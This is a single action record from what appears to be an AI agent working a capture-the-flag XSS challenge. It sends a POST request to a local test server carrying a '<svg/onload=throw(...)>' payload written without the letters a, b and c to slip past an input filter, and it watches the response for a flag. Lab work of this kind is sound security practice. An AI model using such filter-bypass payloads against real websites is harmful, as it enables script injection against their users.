# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试完全不含a/b/c字符的SVG+throw payload绕过过滤

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证payload是否消除Sorry提示并返回flag或触发XSS","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32786/page\", \"method\": \"POST\", \"post-params\": \"name=\u003csvg/onload=throw('XSS')\u003e\", \"keyword\": \"Sorry\", \"regexp-match\": \"(?i)(flag|\\\\{[a-z0-9_-]+\\\\})\", \"show-request\": \"yes\", \"timeout\": 10, \"https\": \"auto\", \"redirect-times\": 3}","human_readable_thought":"测试完全不含a/b/c字符的SVG+throw payload绕过过滤","identifier":"no_abc_xss_bypass_test","next_movements":[{"id":"no_abc_payload_test","op":"doing"}]}
```

